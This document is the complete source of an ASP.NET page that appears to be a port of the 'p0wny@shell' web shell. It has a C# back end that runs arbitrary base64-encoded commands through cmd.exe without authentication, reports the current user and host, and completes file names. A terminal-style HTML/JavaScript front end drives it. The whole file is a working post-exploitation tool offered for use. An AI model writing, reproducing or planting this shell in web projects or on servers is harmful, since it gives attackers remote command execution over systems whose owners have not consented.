<%@ Page Language="C#" Debug="false" ValidateRequest="false" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Text.RegularExpressions" %>
<script runat="server">

static string B64Encode(string s) {
    if (s == null) s = "";
    return Convert.ToBase64String(Encoding.UTF8.GetBytes(s));
}

static string B64Decode(string s) {
    if (string.IsNullOrEmpty(s)) return "";
    try { return Encoding.UTF8.GetString(Convert.FromBase64String(s)); }
    catch { return ""; }
}

static string JsonEsc(string s) {
    if (s == null) return "";
    StringBuilder sb = new StringBuilder();
    foreach (char c in s) {
        switch (c) {
            case '"':  sb.Append("\\\""); break;
            case '\\': sb.Append("\\\\"); break;
            case '\n': sb.Append("\\n");  break;
            case '\r': sb.Append("\\r");  break;
            case '\t': sb.Append("\\t");  break;
            default:
                if (c < ' ') sb.AppendFormat("\\u{0:x4}", (int)c);
                else sb.Append(c);
                break;
        }
    }
    return sb.ToString();
}

static string ExpandPath(string path) {
    if (string.IsNullOrEmpty(path)) return path;
    string home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
    if (path == "~") return home;
    if (path.StartsWith("~/") || path.StartsWith("~\\"))
        return Path.Combine(home, path.Substring(2));
    return path;
}

static string ExecuteCommand(string cmd, string cwd) {
    try {
        ProcessStartInfo psi = new ProcessStartInfo();
        psi.FileName = "cmd.exe";
        psi.Arguments = "/c " + cmd;
        psi.RedirectStandardOutput = true;
        psi.RedirectStandardError = true;
        psi.UseShellExecute = false;
        psi.CreateNoWindow = true;
        if (Directory.Exists(cwd)) psi.WorkingDirectory = cwd;
        Process p = Process.Start(psi);
        string stdout = p.StandardOutput.ReadToEnd();
        string stderr = p.StandardError.ReadToEnd();
        p.WaitForExit();
        return stdout + stderr;
    } catch (Exception ex) {
        return "Error executing command: " + ex.Message;
    }
}

static string FeatureShell(string cmd, string cwd) {
    string stdout = "";
    string newCwd = cwd;
    if (string.IsNullOrEmpty(newCwd) || !Directory.Exists(newCwd))
        newCwd = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);

    if (Regex.IsMatch(cmd, @"^\s*cd\s*$")) {
        newCwd = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
    }
    else if (Regex.IsMatch(cmd, @"^\s*cd\s+.+\s*$")) {
        Match m = Regex.Match(cmd, @"^\s*cd\s+(.+?)\s*$");
        string target = m.Groups[1].Value.Trim().Trim('"');
        target = ExpandPath(target);
        try {
            string resolved = Path.IsPathRooted(target) ? target : Path.Combine(newCwd, target);
            resolved = Path.GetFullPath(resolved);
            if (Directory.Exists(resolved)) newCwd = resolved;
            else stdout = "The system cannot find the path specified: " + resolved;
        } catch (Exception ex) { stdout = ex.Message; }
    }
    else {
        stdout = ExecuteCommand(cmd, newCwd);
    }
    return "{\"stdout\":\"" + B64Encode(stdout) + "\",\"cwd\":\"" + B64Encode(newCwd) + "\"}";
}

static string FeatureHint(string fileName, string cwd, string type) {
    var files = new List<string>();
    if (string.IsNullOrEmpty(cwd) || !Directory.Exists(cwd))
        cwd = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
    try {
        if (type == "cmd") {
            string pathEnv = Environment.GetEnvironmentVariable("PATH") ?? "";
            foreach (string dir in pathEnv.Split(';')) {
                if (string.IsNullOrWhiteSpace(dir) || !Directory.Exists(dir)) continue;
                try {
                    foreach (string ext in new[] { "*.exe", "*.bat", "*.cmd" }) {
                        foreach (string f in Directory.GetFiles(dir, fileName + ext))
                            files.Add(Path.GetFileNameWithoutExtension(f));
                    }
                } catch { }
            }
        } else {
            string dirPart = cwd; string namePart = fileName;
            if (fileName.Contains("\\") || fileName.Contains("/")) {
                string full = Path.IsPathRooted(fileName) ? fileName : Path.Combine(cwd, fileName);
                dirPart = Path.GetDirectoryName(full); namePart = Path.GetFileName(full);
            }
            if (Directory.Exists(dirPart)) {
                foreach (string entry in Directory.GetFileSystemEntries(dirPart, namePart + "*")) {
                    bool isDir = Directory.Exists(entry);
                    files.Add(Path.GetFileName(entry) + (isDir ? "\\" : ""));
                }
            }
        }
    } catch { }
    StringBuilder sb = new StringBuilder("{\"files\":[");
    for (int i = 0; i < files.Count; i++) {
        if (i > 0) sb.Append(",");
        sb.Append("\"" + B64Encode(files[i]) + "\"");
    }
    sb.Append("]}");
    return sb.ToString();
}

void Page_Load(object sender, EventArgs e) {
    string feature = Request.QueryString["feature"];
    if (string.IsNullOrEmpty(feature)) feature = Request.Form["feature"];
    if (string.IsNullOrEmpty(feature)) return;

    Response.ContentType = "application/json";
    Response.Cache.SetCacheability(HttpCacheability.NoCache);
    string result = "{}";
    try {
        if (feature == "shell") {
            string cmd = B64Decode(Request.Form["cmd"]);
            string cwd = B64Decode(Request.Form["cwd"]);
            result = FeatureShell(cmd, cwd);
        }
        else if (feature == "pwd") {
            string cwd = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            string user = Environment.UserName;
            string host = Environment.MachineName;
            result = "{\"cwd\":\""  + B64Encode(cwd)  + "\","
                   + "\"user\":\"" + B64Encode(user) + "\","
                   + "\"host\":\"" + B64Encode(host) + "\"}";
        }
        else if (feature == "hint") {
            string fileName = B64Decode(Request.Form["filename"]);
            string cwd = B64Decode(Request.Form["cwd"]);
            string type = Request.Form["type"];
            result = FeatureHint(fileName, cwd, type);
        }
    } catch (Exception ex) {
        result = "{\"error\":\"" + JsonEsc(ex.Message) + "\"}";
    }
    Response.Write(result);
    Response.End();
}

</script>
<!DOCTYPE html>
<html>
<head>
<title>p0wny@shell:~#</title>
<meta charset="UTF-8">
<style>
html,body{margin:0;padding:0;background:#333;color:#20c20e;font-family:monospace;height:100%;}
#shell{font-size:10pt;padding:5px;}
#shell-content{white-space:pre-wrap;margin:0;}
#shell-cmd{background:transparent;color:#20c20e;border:none;outline:none;font-family:monospace;font-size:10pt;flex-grow:1;}
#shell-input{display:flex;}
#shell-input #shell-cwd{padding-right:5px;}
.prompt{color:#20c20e;}
</style>
</head>
<body>
<div id="shell">
<pre id="shell-content">
   ___                       ___      _       _ _
  / _ \__      ___ __  _   _( _ )  __| |__ __| | |
 / /_)/\ \ /\ / / '_ \| | | / _ \ / _` |\ V /| | |
/ ___/  \ V  V /| | | | |_| \___/| (_| | | | |_|_|
\/       \_/\_/ |_| |_|\__, |    \__,_| |_| (_(_)
                       |___/
</pre>
<div id="shell-input">
<span id="shell-cwd" class="prompt">loading...</span>
<span class="prompt">$&nbsp;</span>
<input id="shell-cmd" autofocus autocomplete="off" spellcheck="false" />
</div>
</div>
<script>
var CWD = '', USER = '', HOST = '';
var history = [], histPos = 0;

function _req(data, cb) {
    var fd = new FormData();
    for (var k in data) fd.append(k, data[k]);
    var x = new XMLHttpRequest();
    x.open("POST", location.pathname + "?feature=" + data.feature);
    x.onload = function(){ try{cb(JSON.parse(x.responseText));}catch(e){cb({error:x.responseText});} };
    x.send(fd);
}
function b64e(s){return btoa(unescape(encodeURIComponent(s)));}
function b64d(s){try{return decodeURIComponent(escape(atob(s)));}catch(e){return "";}}
function esc(s){return s.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');}
function print(s){
    var el=document.getElementById("shell-content");
    el.innerHTML+=s;
    window.scrollTo(0,document.body.scrollHeight);
}
function setPrompt(){
    document.getElementById("shell-cwd").innerText = USER + "@" + HOST + ":" + CWD;
}
function run(cmd){
    print(esc(USER + "@" + HOST + ":" + CWD + " $ " + cmd + "\n"));
    _req({feature:"shell", cmd:b64e(cmd), cwd:b64e(CWD)}, function(r){
        if (r.error){ print("ERROR: " + esc(r.error) + "\n"); return; }
        if (r.stdout) print(esc(b64d(r.stdout)));
        if (r.cwd){ CWD = b64d(r.cwd); setPrompt(); }
    });
}
document.getElementById("shell-cmd").addEventListener("keydown", function(e){
    if (e.key === "Enter"){
        var c = this.value; this.value = "";
        if (c.trim()){ history.push(c); histPos = history.length; run(c); }
    } else if (e.key === "ArrowUp"){
        if (histPos > 0){ histPos--; this.value = history[histPos]; }
        e.preventDefault();
    } else if (e.key === "ArrowDown"){
        if (histPos < history.length-1){ histPos++; this.value = history[histPos]; }
        else { histPos = history.length; this.value = ""; }
        e.preventDefault();
    }
});
_req({feature:"pwd"}, function(r){
    if (r.cwd) CWD = b64d(r.cwd);
    if (r.user) USER = b64d(r.user);
    if (r.host) HOST = b64d(r.host);
    setPrompt();
});
</script>
</body>
</html>
